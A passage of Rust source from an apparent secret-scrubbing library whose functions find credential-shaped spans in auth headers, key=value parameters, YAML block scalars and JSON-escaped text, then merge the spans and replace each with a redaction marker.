    let from = k.saturating_sub(256);
    let line = b[from..k]
        .iter()
        .rposition(|c| matches!(c, b'\r' | b'\n'))
        .map_or(from, |p| from + p + 1);
    let s = &b[line..k];
    let mut open = [false; 2];
    for p in 1..s.len() {
        let q = usize::from(s[p] == b'"');
        if s[p - 1] == b'(' && matches!(s[p], b'"' | b'\'') {
            open[q] = true;
        } else if s.get(p + 1) == Some(&b')') && matches!(s[p], b'"' | b'\'') && open[q] {
            return true;
        }
    }
    false
}

/// chela#541: the longest masked rule-A value whose inner keys still read their own values
/// (see `base_spans`). Bounded, so a byte is rescanned by at most a few dozen nested keys.
const INNER_KEY_SCAN: usize = 256;

/// chela#541: rule A with a spaced `name = "v"` (`sp`) too. It owns a QUOTED value only, and
/// only after a call's string argument on its line (`input('Password: '); api_key = "v"`),
/// where main's old mask ran to the line end; elsewhere `password = 'x'` stays code, as on main.
fn rule_a_extra() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        let src = PATTERNS[AUTH_PARAM_A].0.replacen(
            "(?:=|(?P<c>",
            r"(?:=|(?P<sp>[ \t]+=)[ \t]*|(?P<c>",
            1,
        );
        Regex::new(&src).expect("rule A with a spaced `=` compiles")
    })
}

/// chela#541: rule A's extra values, a span producer of its own: [`base_spans`] runs rule A as
/// before and these spans only join its spans, so they can add masks and never remove one.
/// Over [`rule_a_extra`], it also reads the bare value of any key after a call's string
/// argument ([`after_call_string`]), a bare `key:` value's keys (`secret: v access_token="w`),
/// and the keys inside a short masked value that holds a `=` or `:` (`"secret=")apikey=" v`).
/// The scan resumes right after each key, so a match it drops never hides the boundary the
/// next key needs (`password = token=v`).
fn rule_a_extra_spans(text: &str) -> Vec<Span> {
    let b = text.as_bytes();
    let (mut spans, mut at, mut auth_end, mut bare_end) = (Vec::new(), 0, 0, 0);
    while let Some(caps) = rule_a_extra().captures_at(text, at) {
        let start = caps.name("s").expect("rule A names its value").start();
        let k = caps
            .name("k2")
            .or_else(|| caps.name("k3"))
            .expect("rule A names its key");
        at = k.end();
        let colon = caps.name("c").is_some();
        let spaced = caps.name("sp").is_some();
        // A bare `key:` value inside an earlier bare `key:` value is a suffix of it (both end
        // where the plain scalar ends), masked already.
        let bare = colon && quoted_end(b, start).is_none();
        if start < auth_end
            || bare && start < bare_end
            || !colon && is_working_dir(text, k.range(), start)
            || spaced && (quoted_end(b, start).is_none() || !after_call_string(b, k.start()))
        {
            continue;
        }
        let (end, value) = rule_a_value(text, start, (k.as_str(), k.start()), colon, true);
        let v = &b[start..end];
        let inner = v.contains(&b'=') || v.contains(&b':');
        auth_end = if value.is_none() && inner {
            start
        } else if bare && value.is_some() {
            bare_end = end;
            start
        } else if value.is_some() && v.len() <= INNER_KEY_SCAN && inner || spaced {
            start
        } else {
            end
        };
        if let Some(value) = value {
            spans.push(Span {
                range: value,
                label: "auth-param".to_string(),
                known: false,
            });
        }
    }
    spans
}

/// A rule-A key whose credential word is `passphrase` (`passphrase`, `gpg_passphrase`).
fn is_passphrase_key(key: &str) -> bool {
    key.len() >= 10 && key[key.len() - 10..].eq_ignore_ascii_case("passphrase")
}

/// chela#440: a template placeholder that names the value it stands for: `YOUR_API_KEY`,
/// `your-token-here` (`your` then `_`/`-` and letters, `_` and `-` only; a digit means a value).
fn is_named_placeholder(v: &[u8]) -> bool {
    v.len() > 5
        && v[..4].eq_ignore_ascii_case(b"your")
        && matches!(v[4], b'_' | b'-')
        && v[5..]
            .iter()
            .all(|c| c.is_ascii_alphabetic() || matches!(c, b'_' | b'-'))
}

/// chela#44: a value made only of printf placeholders (`%s`, `%-10.3f`, git's `%G?`).
fn only_placeholders(v: &[u8]) -> bool {
    let mut k = 0;
    while k < v.len() {
        // `%2F` reads as a percent-escape, a value byte (fail-closed over `%2d`).
        if v[k] != b'%'
            || v.get(k + 1..k + 3)
                .is_some_and(|h| h.iter().all(u8::is_ascii_hexdigit))
        {
            return false;
        }
        k += 1 + v[k + 1..]
            .iter()
            .take_while(|c| b"-+ #0".contains(c))
            .count();
        k += v[k..].iter().take_while(|c| c.is_ascii_digit()).count();
        if v.get(k) == Some(&b'.') {
            let d = v[k + 1..].iter().take_while(|c| c.is_ascii_digit()).count();
            if d == 0 {
                return false;
            }
            k += 1 + d;
        }
        if !v
            .get(k)
            .is_some_and(|c| c.is_ascii_alphabetic() || *c == b'?')
        {
            return false;
        }
        k += 1 + usize::from(v.get(k + 1) == Some(&b'?'));
    }
    !v.is_empty()
}

/// chela#44 round 3b: the longest `(..)`, `{..}` or backtick group read as one (see
/// [`group_close`]).
const GROUP_MAX: usize = 256;

/// chela#44 round 3: the end of the group that opens at `p` (`(`, `{` or a backtick),
/// nesting counted, within its line; `None` when it does not close there.
fn group_close(b: &[u8], p: usize) -> Option<usize> {
    // Round 3b: a group must close within `GROUP_MAX` bytes, so each key costs a bounded scan
    // (an unclosed `$(a ` repeated on one line stays linear); a longer one is not a group.
    let b = &b[..b.len().min(p + GROUP_MAX)];
    let close = match b[p] {
        b'(' => b')',
        b'{' => b'}',
        c => {
            return b[p + 1..]
                .iter()
                .position(|x| *x == c || matches!(x, b'\r' | b'\n'))
                .filter(|k| b[p + 1 + k] == c)
                .map(|k| p + k + 2)
        }
    };
    let mut depth = 0usize;
    for (k, &c) in b[p..].iter().enumerate() {
        #[cfg(test)]
        value_read(1);
        match c {
            b'\r' | b'\n' => return None,
            _ if c == b[p] => depth += 1,
            _ if c == close && depth == 1 => return Some(p + k + 1),
            _ if c == close => depth -= 1,
            _ => {}
        }
    }
    None
}

/// [`group_close`], or for a group left open the run to the next blank or shell
/// metacharacter (the value is then masked, so this only bounds it).
fn group_end(b: &[u8], p: usize) -> usize {
    let end = group_close(b, p).unwrap_or_else(|| {
        p + 1
            + b[p + 1..]
                .iter()
                .take_while(|c| !c.is_ascii_whitespace() && !b";&|<>`".contains(c))
                .count()
    });
    #[cfg(test)]
    value_read(end - p);
    end
}

/// chela#44 round 3: the whole value is ONE shell reference: `$NAME`, `${NAME}` (an upper-case
/// name: `$ecret123` is a value), one `$(..)` or one backtick substitution.
fn is_reference(v: &[u8]) -> bool {
    let name = |n: &[u8]| {
        n.first().is_some_and(|c| !c.is_ascii_digit())
            && n.iter()
                .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || *c == b'_')
    };
    match v {
        [b'$', b'{', inner @ .., b'}'] => name(inner),
        [b'$', b'(', ..] => group_close(v, 1) == Some(v.len()),
        [b'`', ..] => group_close(v, 0) == Some(v.len()),
        [b'$', rest @ ..] => name(rest),
        _ => false,
    }
}

/// chela#44: a dotted identifier with no digit at `k` (letters, `_`, `.`): its end.
fn ident_end(v: &[u8], k: usize) -> usize {
    if !v
        .get(k)
        .is_some_and(|c| c.is_ascii_alphabetic() || *c == b'_')
    {
        return k;
    }
    k + v[k..]
        .iter()
        .take_while(|c| c.is_ascii_alphabetic() || b"_.".contains(c))
        .count()
}

/// chela#44 round 3: a call `callee(ARGS)` or subscript `callee[ARGS]` at `k`: its end. The
/// callee is a dotted identifier with no digit; ARGS is empty or a comma list of quoted
/// literals, such identifiers and nested calls (8 deep at most). `None` when not one.
fn is_call(v: &[u8], k: usize) -> Option<usize> {
    fn args(v: &[u8], mut k: usize, close: u8, depth: usize) -> Option<usize> {
        let blanks = |v: &[u8], k: usize| k + v[k..].iter().take_while(|c| **c == b' ').count();
        k = blanks(v, k);
        if v.get(k) == Some(&close) {
            return Some(k + 1);
        }
        loop {
            k = match v.get(k)? {
                q @ (b'"' | b'\'') => k + 2 + v[k + 1..].iter().position(|c| c == q)?,
                _ => {
                    let e = ident_end(v, k);
                    match v.get(e) {
                        _ if e == k => return None,
                        Some(b'(' | b'[') if depth < 8 => call_at(v, k, depth + 1)?,
                        _ => e,
                    }
                }
            };
            k = blanks(v, k);
            match v.get(k)? {
                b',' => k = blanks(v, k + 1),
                c if *c == close => return Some(k + 1),
                _ => return None,
            }
        }
    }
    fn call_at(v: &[u8], k: usize, depth: usize) -> Option<usize> {
        let e = ident_end(v, k);
        match v.get(e) {
            Some(b'(') if e > k => args(v, e + 1, b')', depth),
            Some(b'[') if e > k => args(v, e + 1, b']', depth),
            _ => None,
        }
    }
    call_at(v, k, 0)
}

/// chela#1075: a bare status word after an auth-header name (`Authorization: required`,
/// `x-api-key: missing`) is a diagnostic, not a credential. Only an unquoted value that is
/// exactly one of these words is kept; any scheme or longer value is still masked.
fn is_benign_header_value(value: &str) -> bool {
    const BENIGN: [&str; 9] = [
        "required",
        "missing",
        "invalid",
        "none",
        "null",
        "denied",
        "expired",
        "unauthorized",
        "forbidden",
    ];
    BENIGN.iter().any(|w| value.eq_ignore_ascii_case(w))
}

/// Whitespace or a shell metacharacter: where an unquoted header token stops.
fn is_token_end(c: char) -> bool {
    c.is_whitespace() || ";|&<>()$`".contains(c)
}

/// Every credential-shape span in `text`, on the original bytes: main's shapes
/// ([`base_spans`]), then the W3-B rules ([`post_spans`]) run on main's masked output and
/// mapped back. Main's masks are never changed, so no text main hides can show. chela#66 #67
/// #54: those are the [`Rules::Main`] spans, and the [`Rules::New`] spans (found on the same
/// original text) join them; the merge replaces the union.
#[must_use]
pub fn pattern_spans(text: &str) -> Vec<Span> {
    match current_only() {
        Some(Only::Main) => return pattern_spans_with(text, Rules::Main),
        Some(Only::New) => return pattern_spans_with(text, Rules::New),
        None => {}
    }
    let mut spans = pattern_spans_with(text, Rules::Main);
    spans.extend(pattern_spans_with(text, Rules::New));
    spans
}

/// [`pattern_spans`] under one rule set.
fn pattern_spans_with(text: &str, rules: Rules) -> Vec<Span> {
    // chela#44 round 3b: rule A's spans join at the end, so the text every other rule reads
    // (main's output, then the W3-B rules over it) is exactly what it was before rule A.
    if rules == Rules::New && rule_a_mode().is_none() {
        let mut spans = with_rule_a(Some(false), || pattern_spans_with(text, rules));
        spans.extend(rule_a_spans(text));
        spans.extend(block_extra_spans(text));
        return spans;
    }
    let mut tokens = Vec::new();
    let mut spans = scan_base(text, &mut tokens, rules);
    let (out, map) = replace_mapped(text, spans.clone());
    // An output offset in the text: a marker maps to its whole source span.
    let orig = |p: usize, start: bool| {
        let i = map.partition_point(|(o, _)| o.end <= p);
        match map.get(i) {
            Some((o, s)) if o.start < p => {
                if start {
                    s.start
                } else {
                    s.end
                }
            }
            _ => i
                .checked_sub(1)
                .map_or(p, |i| p + map[i].1.end - map[i].0.end),
        }
    };
    let markers: Vec<_> = map.iter().map(|(o, _)| o.clone()).collect();
    for s in post_spans(&out, &tokens, &markers, rules) {
        spans.push(Span {
            range: orig(s.range.start, true)..orig(s.range.end, false),
            ..s
        });
    }
    spans
}

/// Main's credential-shape spans (origin/main 903b213e, unchanged). `tokens` collects the
/// W3-B (chela#1387) tokens after an unknown scheme that main leaves visible.
fn base_spans(text: &str, tokens: &mut Vec<(String, bool)>, rules: Rules) -> Vec<Span> {
    let mut spans = Vec::new();
    for (i, (re, label)) in patterns().iter().enumerate() {
        // Every auth-param match needs an `=`: skip the scan on text with none. Rule A is not
        // main's: [`Rules::Main`] never reads it; it needs `=`, `:` or a `%3D`.
        let mode = rule_a_mode();
        if i == AUTH_PARAM && !text.contains('=')
            || i == AUTH_PARAM_A
                && (rules == Rules::Main || mode == Some(false) || !text.contains(['=', ':', '%']))
            || i >= NEW_SHAPES && rules == Rules::Main
            || i != AUTH_PARAM_A && mode == Some(true)
        {
            continue;
        }
        if i == AUTH_PARAM_A && extras() {
            spans.extend(rule_a_extra_spans(text));
        }
        let mut auth_end = 0;
        for caps in re.captures_iter(text) {
            let m = caps
                .name("s")
                .unwrap_or_else(|| caps.get(0).expect("group 0"));
            let mut range = m.range();
            if i == AUTH_HEADER || i == AUTH_TUPLE {
                // An already-masked value is not a value; an unquoted one is bounded. A match
                // inside the value of an earlier one is masked already: skipping it keeps a
                // long chained list from being rescanned once per match.
                if i == AUTH_HEADER && rules == Rules::Main && m.as_str().starts_with("[REDACTED:")
                    || range.end <= auth_end
                {
                    continue;
                }
                // chela#1295: a quoted value (the tuple form is always quoted) that holds a
                // parameter list or a quoted token with quotes of its own
                // (`'Digest username="u", …'`, JSON `"Digest username=\"u\", …"`) runs past the
                // capture, which stops at the first inner quote.
                let capture_end = range.end;
                let (len, scanned) = unquoted_header_len(&text[range.start..]);
                if caps.name("q").is_some() || i == AUTH_TUPLE {
                    range.end = range.end.max(range.start + len);
                    // F1 (fix round 2): the `{0,8192}` bound can stop a quoted value before
                    // its closing quote. The greedy capture stops only at a terminator, so a
                    // non-terminator at the capture end means the bound cut it: mask to the
                    // true quoted end.
                    if i == AUTH_HEADER
                        && caps.name("q").is_some()
                        && capture_end < text.len()
                        && !matches!(
                            text.as_bytes()[capture_end],
                            b'"' | b'\'' | b'\\' | b'\r' | b'\n'
                        )
                    {
                        range.end = range.end.max(quoted_mask_end(text.as_bytes(), range.start));
                    }
                } else {
                    range.end = range.start + len;
                    if range.end == range.start || is_benign_header_value(&text[range.clone()]) {
                        continue;
                    }
                    // W3-B: collect only; main's spans are unchanged.
                    if let Some((t, e)) = unknown_scheme_token(&text[range.start..], len, rules) {
                        let t = range.start + t;
                        let tok = token_run(&text.as_bytes()[t..], rules);
                        tokens.push((text[t..t + tok].to_string(), range.start + e > t + tok));
                    }
                }
                // chela#54: a value that is only whole markers is masked already; bytes glued
                // to one are not, and go with it.
                if rules == Rules::New
                    && i == AUTH_HEADER
                    && !range.is_empty()
                    && marker_run(text, range.start) == range.len()
                {
                    auth_end = auth_end.max(range.end);
                    continue;
                }
                // Skip past text a parse proved credential-free (a repeated same-line header
                // otherwise re-parses its 8 KiB prefix once per match). Never past the mask,
                // and never past a second auth-header keyword (T1): that match must still be
                // processed, or its credential would stay visible.
                let mut skip_to = range.start + scanned;
                if scanned > range.end.saturating_sub(range.start) {
                    if let Some(k) = next_auth_keyword(&text[range.start..range.start + scanned]) {
                        skip_to = range.start + k;
                    }
                }
                auth_end = range.end.max(skip_to);
            }
            if i == AUTH_PARAM_A {
                // A match inside an earlier value is part of it.
                if range.start < auth_end {
                    continue;
                }
                let k = caps
                    .name("k2")
                    .or_else(|| caps.name("k3"))
                    .expect("rule A names its key");
                let colon = caps.name("c").is_some();
                if !colon && is_working_dir(text, k.range(), range.start) {
                    continue;
                }
                let (end, value) =
                    rule_a_value(text, range.start, (k.as_str(), k.start()), colon, false);
                // An exempt value holding `=`/`:` (whole markers) is not skipped: a key in it
                // still reads its own value.
                let v = &text.as_bytes()[range.start..end];
                auth_end = if value.is_none() && (v.contains(&b'=') || v.contains(&b':')) {
                    range.start
                } else {
                    end
                };
                match value {
                    Some(value) => range = value,
                    None => continue,
                }
            }
            if i == AUTH_PARAM {
                // `auth_end` is this pattern's own: a match inside an earlier value is skipped.
                if range.start < auth_end || rules == Rules::Main && is_marker_at(text, range.start)
                {
                    continue;
                }
                let b = text.as_bytes();
                // `password == ""` is a comparison, not a value.
                if b.get(range.start) == Some(&b'=') {
                    continue;
                }
                let key = caps
                    .name("k1")
                    .or_else(|| caps.name("k2"))
                    .map_or("", |m| m.as_str());
                let end = match quoted_end(b, range.start) {
                    Some(end) => end,
                    None => {
                        // A bare value must look like a credential: 8+ characters — unless its
                        // key is password-type (B71, chela#1317) — no printf placeholder
                        // (`signature=%G?`; a `%2F` escape is fine), not a call
                        // (`client.send(x)`: an identifier path before `(`).
                        let end = bare_param_end(b, range.start);
                        let value = &b[range.start..end];
                        let placeholder = value.iter().enumerate().any(|(k, c)| {
                            *c == b'%'
                                && !value
                                    .get(k + 1..k + 3)
                                    .is_some_and(|h| h.iter().all(u8::is_ascii_hexdigit))
                        });
                        let path = value
                            .first()
                            .is_some_and(|c| c.is_ascii_alphabetic() || *c == b'_')
                            && value
                                .iter()
                                .all(|c| c.is_ascii_alphanumeric() || b"_.".contains(c));
                        let too_short = value.len() < 8 && !is_password_type_key(key);
                        if too_short || placeholder || path && b.get(end) == Some(&b'(') {
                            continue;
                        }
                        end
                    }
                };
                // chela#54: a value of whole markers only is masked already.
                if end == range.start
                    || rules == Rules::New && marker_run(text, range.start) == end - range.start
                {
                    continue;
                }
                (range.end, auth_end) = (end, end);
            }
            if i == GLUED_SK && !glued_sk_is_key(text, &m) {
                continue;
            }
            // A 17th key-id character: a longer word, not an AWS key id.
            if i == AWS_KEY_ID && m.as_str().len() > 20 {
                continue;
            }
            if i == AUTH_WORD
                && caps
                    .name("k")
                    .is_some_and(|k| k.as_str().eq_ignore_ascii_case("token"))
                && !token_value_is_key(m.as_str())
            {
                continue;
            }
            spans.push(Span {
                range,
                label: (*label).to_string(),
                known: false,
            });
        }
    }
    spans
}

/// chela#67: the same-length view of `text` in which each JSON-escaped line break reads as a
/// real one: `\` + `n` becomes a blank and LF, `\` + `r` a blank and CR (a run of backslashes
/// keeps its earlier ones). The patterns' word boundaries and line rules then see a header
/// after `\n` as the line start it is. chela#440: `\` + `t` becomes a blank and TAB the same
/// way, so a key after an escaped tab (`\tx-api-key: v`) is a whole word, as after a real one.
/// `None` when there is nothing to swap.
fn escape_view(text: &str) -> Option<String> {
    let b = text.as_bytes();
    let mut view: Option<Vec<u8>> = None;
    let mut i = 0;
    while i + 1 < b.len() {
        if b[i] == b'\\' && matches!(b[i + 1], b'n' | b'r' | b't') {
            let v = view.get_or_insert_with(|| b.to_vec());
            let real = match b[i + 1] {
                b'n' => b'\n',
                b'r' => b'\r',
                _ => b'\t',
            };
            (v[i], v[i + 1]) = (b' ', real);
            i += 2;
        } else {
            i += 1;
        }
    }
    String::from_utf8(view?).ok()
}

/// chela#67: spans found on the [`escape_view`] of `text`, as ranges of `text`. A range may not
/// cut an escape in two: an end between the `\` and its letter stops before the `\`, a start
/// there begins after the letter.
fn snap(spans: Vec<Span>, text: &str, view: &str) -> Vec<Span> {
    let (t, v) = (text.as_bytes(), view.as_bytes());
    let second = |p: usize| {
        p > 0
            && p < t.len()
            && matches!(t[p], b'n' | b'r' | b't')
            && matches!(v[p], b'\n' | b'\r' | b'\t')
            && t[p - 1] == b'\\'
            && v[p - 1] == b' '
    };
    spans
        .into_iter()
        .map(|s| Span {
            range: s.range.start + usize::from(second(s.range.start))
                ..s.range.end - usize::from(second(s.range.end)),
            ..s
        })
        .filter(|s| s.range.start < s.range.end)
        .collect()
}

/// Every span of main's shapes ([`base_spans`]) and the structural block rule
/// ([`block_spans`]) on `text`, and the same two on its [`escape_view`]. Only adds masks to
/// main's, so no text main hides can show (chela#66, chela#67).
fn scan_base(text: &str, tokens: &mut Vec<(String, bool)>, rules: Rules) -> Vec<Span> {
    if rules == Rules::Main {
        return base_spans(text, tokens, rules);
    }
    // The view's spans go first: for a range both find, the shape main reads on a real break
    // (`auth-header`) names it, as it does on text with real line breaks.
    let mut spans = Vec::new();
    if let Some(view) = escape_view(text) {
        spans.extend(snap(base_spans(&view, tokens, rules), text, &view));
        spans.extend(snap(block_spans(&view, true), text, &view));
    }
    spans.extend(base_spans(text, tokens, rules));
    spans.extend(block_spans(text, true));
    spans
}

/// chela#66: a credential key (as [`is_credential_param_name`]) with a `:`; the rule in
/// [`block_spans`] reads what follows.
const BLOCK_KEY: &str = r#"(?i)(?:^|[^A-Za-z0-9+]|\\[nrt])(?P<k>(?:[A-Za-z0-9]*[_.\-]+)?(?:password|passwd|pwd|secret|token|api_?key|signature|credential|passphrase))(?P<cq>\\?["'])?[ \t]*:[ \t]*(?P<s>)"#;

fn block_key() -> &'static Regex {
    static KEY: OnceLock<Regex> = OnceLock::new();
    KEY.get_or_init(|| Regex::new(BLOCK_KEY).expect("block key compiles"))
}

/// The end of the line that starts at `from` (its first line-break byte, or the end).
fn line_end(b: &[u8], from: usize) -> usize {
    from + b[from..]
        .iter()
        .take_while(|c| !matches!(c, b'\r' | b'\n'))
        .count()
}

/// The start of the line after the break at `at` (`\r\n` is one break); `at` itself at the end.
fn after_break(b: &[u8], at: usize) -> usize {
    match (b.get(at), b.get(at + 1)) {
        (Some(b'\r'), Some(b'\n')) => at + 2,
        (Some(b'\r' | b'\n'), _) => at + 1,
        _ => at,
    }
}

/// chela#66: the end of a YAML block scalar header at `s` (`|` or `>`, chomping and indent
/// digits, blanks, an optional comment): the line break that ends its line, or the end.
fn block_header(b: &[u8], s: usize) -> Option<usize> {
    // Anchors and tags may come before the indicator (`&a |`, `!!binary |`).
    let mut s = s;
    while matches!(b.get(s), Some(b'&' | b'!')) {
        s += b[s..]
            .iter()
            .take_while(|c| !matches!(c, b' ' | b'\t' | b'\r' | b'\n'))
            .count();
        s += b[s..]
            .iter()
            .take_while(|c| matches!(c, b' ' | b'\t'))
            .count();
    }
    if !matches!(b.get(s), Some(b'|' | b'>')) {
        return None;
    }
    let mut j = s + 1;
    while matches!(b.get(j), Some(b'+' | b'-' | b'0'..=b'9')) {
        j += 1;
    }
    let blanks = b[j..]
        .iter()
        .take_while(|c| matches!(c, b' ' | b'\t'))
        .count();
    // Only a line break, the end or a comment may follow: the line is scanned to its end
    // only then, and the caller skips what the header took, so a long line of `k: |` reads
    // each byte once.
    match b.get(j + blanks) {
        None | Some(b'\r' | b'\n') => Some(j + blanks),
        Some(b'#') if blanks > 0 => Some(line_end(b, j + blanks)),
        _ => None,
    }
}

/// chela#66 round 2: the block scalars in text that holds no line break any more (a one-line
/// sink flattened it): a credential key and a block indicator, and what follows on the line
/// is the block, since its end cannot be told. Only for those sinks.
#[must_use]
pub fn flat_block_spans(text: &str) -> Vec<Span> {
    let b = text.as_bytes();
    if b.iter().any(|c| matches!(c, b'\r' | b'\n')) {
        return Vec::new();
    }
    let mut spans = Vec::new();
    let mut covered = 0;
    for caps in block_key().captures_iter(text) {
        let (Some(k), Some(s)) = (caps.name("k"), caps.name("s")) else {
            continue;
        };
        let mut at = s.start();
        while matches!(b.get(at), Some(b'&' | b'!')) {
            at += b[at..].iter().take_while(|c| **c != b' ').count();
            at += b[at..].iter().take_while(|c| **c == b' ').count();
        }
        if s.start() < covered || !is_credential_param_name(k.as_str()) {
            continue;
        }
        if matches!(b.get(at), Some(b'|' | b'>')) && at + 1 < b.len() {
            covered = b.len();
            spans.push(Span {
                range: s.start()..b.len(),
                label: "auth-param".to_string(),
                known: false,
            });
        }
    }
    spans
}

/// Whether the line content at `at` (up to `end`) is a YAML mapping key (`word:` then a blank
/// or the end).
fn is_mapping_key(b: &[u8], at: usize, end: usize) -> bool {
    let word = b[at..end]
        .iter()
        .take_while(|c| c.is_ascii_alphanumeric() || b"_.-\"'".contains(c))
        .count();
    let blanks = b[at + word..end]
        .iter()
        .take_while(|c| matches!(c, b' ' | b'\t'))
        .count();
    word > 0
        && b.get(at + word + blanks) == Some(&b':')
        && matches!(
            b.get(at + word + blanks + 1),
            None | Some(b' ' | b'\t' | b'\r' | b'\n')
        )
}

/// Whether the line content at `at` is a YAML list item (`- a`).
fn is_list_item(b: &[u8], at: usize) -> bool {
    b.get(at) == Some(&b'-') && matches!(b.get(at + 1), None | Some(b' ' | b'\t' | b'\r' | b'\n'))
}

/// chela#66: structural block rule for a credential key: whatever the YAML value is made of
/// after the key's own line is masked as a whole (`next_line` off: the block scalar only).
/// - a block scalar (`password: |`, `secret: >-`, with a comment or not): from the indicator
///   through the last line indented more than the key (blank lines inside stay in it);
/// - a password key with an empty value (`password:`) at a key position: the lines indented
///   more than the key, or else one line at its own indent that is not a mapping key, a
///   comment or a document marker (`password:` then `hunter2`).
///
/// Lines are real breaks; [`scan_base`] runs it on the [`escape_view`] for JSON-escaped ones.
/// A candidate inside a block already taken is skipped, and every line is read once.
fn block_spans(text: &str, next_line: bool) -> Vec<Span> {
    block_spans_with(text, next_line, false)
}

/// chela#440 (#377): [`block_spans`] that also masks a nested mapping or list under the key
/// and a list at the key's own indent. A span producer of its own: its spans only join the
/// rest ([`pattern_spans_with`], [`scrub_one_line`]), never the text another rule reads.
fn block_extra_spans(text: &str) -> Vec<Span> {
    if !extras() {
        return Vec::new();
    }
    let mut spans = block_spans_with(text, true, true);
    if let Some(view) = escape_view(text) {
        spans.extend(snap(block_spans_with(&view, true, true), text, &view));
    }
    spans
}

fn block_spans_with(text: &str, next_line: bool, extra: bool) -> Vec<Span> {
    let b = text.as_bytes();
    let (mut spans, mut covered) = (Vec::new(), 0);
    // The start of the line holding the last key looked at, kept forward so a long single line
    // with many keys is not rescanned from its start for each.
    let (mut seen, mut line) = (0, 0);
    for caps in block_key().captures_iter(text) {
        let (Some(k), Some(s)) = (caps.name("k"), caps.name("s")) else {
            continue;
        };
        let (key, s) = (k.as_str(), s.start());
        if s < covered || !is_credential_param_name(key) {
            continue;
        }
        if let Some(i) = b[seen..k.start()]
            .iter()
            .rposition(|c| matches!(c, b'\r' | b'\n'))
        {
            line = seen + i + 1;
        }
        seen = k.start();
        // The key stands at a line start when only blanks, `- ` and a quote precede it.
        let lead = b[line..k.start()]
            .iter()
            .rev()
            .take_while(|c| matches!(c, b' ' | b'\t' | b'-' | b'"' | b'\'' | b'\\'))
            .count();
        // ... or a quote opens a string right before it (`{"o":"password:` in a JSON value).
        let at_key =
            line + lead == k.start() || k.start() > 0 && matches!(b[k.start() - 1], b'"' | b'\'');
        let col = if line + lead == k.start() {
            k.start() - line
        } else {
            b[line..]
                .iter()
                .take_while(|c| matches!(c, b' ' | b'\t'))
                .count()
        };
        let (header, from) = match block_header(b, s) {
            Some(end) => (true, end),
            None if next_line && at_key && matches!(b.get(s), Some(b'\r' | b'\n')) => (false, s),
            None => continue,
        };
        if header {
            // The header line (a comment may hold more keys) is read.
            covered = covered.max(from);
        }
        // The lines after `from`: content is indented more than the key.
        let (mut first, mut last, mut j) = (None, 0, after_break(b, from));
        while j < b.len() {
            let end = line_end(b, j);
            let indent = b[j..end]
                .iter()
                .take_while(|c| matches!(c, b' ' | b'\t'))
                .count();
            if j + indent < end && indent <= col {
                break;
            }
            if j + indent < end {
                first.get_or_insert(j + indent);
                last = end
                    - b[j + indent..end]
                        .iter()
                        .rev()
                        .take_while(|c| matches!(c, b' ' | b'\t'))
                        .count();
            }
            j = after_break(b, end);
        }
        // A bare one-line scalar covers no later key: the keys on that line still count.
        let multi = header || first.is_some();
        let range = match (header, first) {
            (true, Some(_)) => s..last,
            // chela#440 (#377): a nested mapping or a list under the key (`password:` then
            // `  correct: horse`) is masked whole like a scalar, fail-closed: its lines can hold
            // the secret itself (the one-line sinks, which flatten it, always masked it).
            // Before it (the shared pipeline), its own keys decide (`password:` then
            // `minLength: 12`).
            (false, Some(f))
                if !extra && (is_mapping_key(b, f, line_end(b, f)) || is_list_item(b, f)) =>
            {
                continue
            }
            (false, Some(f)) => f..last,
            // A bare scalar at the key's own indent: `password:` then `hunter2`.
            (false, None) if j < b.len() => {
                let at = j + b[j..]
                    .iter()
                    .take_while(|c| matches!(c, b' ' | b'\t'))
                    .count();
                let end = line_end(b, at);
                let mapping_key = is_mapping_key(b, at, end);
                let end = end
                    - b[at..end]
                        .iter()
                        .rev()
                        .take_while(|c| matches!(c, b' ' | b'\t'))
                        .count();
                // chela#440 (#377): a list at the key's own indent (`token:` then `- a`) is the
                // key's value: masked through its last item, fail-closed.
                if extra && is_list_item(b, at) && at - j == col {
                    let mut last = end;
                    let mut n = after_break(b, line_end(b, at));
                    while n < b.len() {
                        let e = line_end(b, n);
                        let ind = b[n..e]
                            .iter()
                            .take_while(|c| matches!(c, b' ' | b'\t'))
                            .count();
                        if n + ind < e && (ind < col || ind == col && !is_list_item(b, n + ind)) {
                            break;
                        }
                        if n + ind < e {
                            last = e;
                        }
                        n = after_break(b, e);
                    }
                    covered = last;
                    spans.push(Span {
                        range: at..last,
                        label: "auth-param".to_string(),
                        known: false,
                    });
                    continue;
                }
                if mapping_key
                    || is_list_item(b, at)
                    || b[at..].starts_with(b"#")
                    || b[at..].starts_with(b"---")
                    || b[at..].starts_with(b"...")
                {
                    continue;
                }
                at..end
            }
            _ => continue,
        };
        if range.start < range.end {
            if multi {
                covered = range.end;
            }
            spans.push(Span {
                range,
                label: "auth-param".to_string(),
                known: false,
            });
        }
    }
    spans
}

/// Merge overlapping `spans` and replace each merged span in `text` once. A merged span
/// takes the label of a known span covering all of it, else the earliest (then longest)
/// pattern span's label, else the earliest span's.
#[must_use]
pub fn replace_spans(text: &str, spans: Vec<Span>) -> String {
    replace_mapped(text, spans).0
}

/// [`replace_spans`], plus the byte ranges of the markers it emitted in the result.
#[must_use]
pub fn replace_spans_marked(text: &str, spans: Vec<Span>) -> (String, Vec<Range<usize>>) {
    let (out, map) = replace_mapped(text, spans);
    (out, map.into_iter().map(|(marker, _)| marker).collect())
}

/// Each marker's output range and the source range it replaced.
type MarkerMap = Vec<(Range<usize>, Range<usize>)>;

/// [`replace_spans`], plus its [`MarkerMap`].
fn replace_mapped(text: &str, mut spans: Vec<Span>) -> (String, MarkerMap) {
    let mut map = Vec::new();
    if spans.is_empty() {
        return (text.to_string(), map);
    }
    // chela#44 round 3: a span off a char boundary is a bug; fail closed (widen it to the
    // enclosing boundaries) instead of panicking or leaving part of a char visible.
    for s in &mut spans {
        debug_assert!(
            text.is_char_boundary(s.range.start) && text.is_char_boundary(s.range.end),
            "span {:?} off a char boundary",
            s.range
        );
        let (mut a, mut z) = (s.range.start.min(text.len()), s.range.end.min(text.len()));
        while !text.is_char_boundary(a) {
            a -= 1;
        }
        while !text.is_char_boundary(z) {
            z += 1;
        }
        s.range = a..z;
    }
    spans.sort_by(|a, b| {
        (a.range.start, std::cmp::Reverse(a.range.end))
            .cmp(&(b.range.start, std::cmp::Reverse(b.range.end)))
    });
    let mut out = String::with_capacity(text.len());
    let mut cursor = 0;
    let mut i = 0;
    while i < spans.len() {
        let start = spans[i].range.start;
        let mut end = spans[i].range.end;
        let mut j = i + 1;
        while j < spans.len() && spans[j].range.start < end {
            end = end.max(spans[j].range.end);
